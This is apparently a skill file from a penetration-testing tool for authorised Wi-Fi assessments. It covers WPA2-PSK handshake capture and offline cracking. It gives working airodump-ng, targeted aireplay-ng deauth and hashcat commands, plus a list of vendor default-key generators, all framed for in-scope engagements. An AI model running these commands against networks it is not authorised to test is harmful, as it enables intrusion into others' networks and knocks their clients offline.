---
name: WPA2-PSK handshake testing
description: Captures a four-way handshake and cracks the passphrase offline. Use when an in-scope Wi-Fi network uses a shared WPA or WPA2 password.
category: Wireless
keywords: [deauth, hashcat]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# WPA2-PSK handshake testing

## Prerequisites

- Monitor-mode-capable adapter on the Wi-Fi channel of the target
  BSSID. Set via `airmon-ng start <iface>`.
- Tools installed: `aircrack-ng` suite, `hcxdumptool`,
  `hcxpcapngtool`, `hashcat`. All in the standard Kali image; on
  the dropbox mode confirm with `which hcxdumptool`.

## Path B: four-way handshake (needs a client + deauth)

```bash
# 1. Start the capture.
sudo airodump-ng --bssid <BSSID> -c <CHANNEL> -w /tmp/cap <mon-iface>

# 2. In a separate session, send a SINGLE targeted deauth to a
#    connected client (NOT broadcast - broadcast deauth is loud
#    and only legal on the engagement's `permitted_actions`).
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT_MAC> <mon-iface>

# 3. Confirm WPA handshake in airodump's header line.
# 4. Stop, convert, crack.
hcxpcapngtool -o /tmp/handshake.hc22000 /tmp/cap-01.cap
hashcat -m 22000 /tmp/handshake.hc22000 /usr/share/wordlists/rockyou.txt
```

## Vendor PSK generators

Some ISPs ship APs with a deterministic PSK derived from the BSSID
or SSID. Try the matching generator BEFORE rockyou:

| Vendor   | Pattern                         | Generator |
|----------|---------------------------------|-----------|
| UPC      | `UPCxxxxxxxx` SSID              | upc-keys / upc-wifi |
| Sky      | `Skyxxxxx`                      | sky-keys / SkyChecker |
| BT       | `BTHub5-xxxx`                   | bt-default-keygen |
| TalkTalk | `TalkTalkxxxxxx`                | talktalk-keygen |

If the SSID matches a known vendor default pattern, the PSK is in
the top 100k attempts of the matching generator. Skip rockyou.

## Evidence

```python
# record this in Oddjob: add_finding or record_fact
```

## ZFP

Two-method evidence:

1. The .hc22000 file with the captured material.
2. A `hashcat --show` line proving the PSK matches the hash.

If both don't exist, the finding is "captured, not cracked" and the
deliverable distinguishes them.

## References

- When the target is WPA3-Personal in transition mode, use the `wpa3-sae` skill.
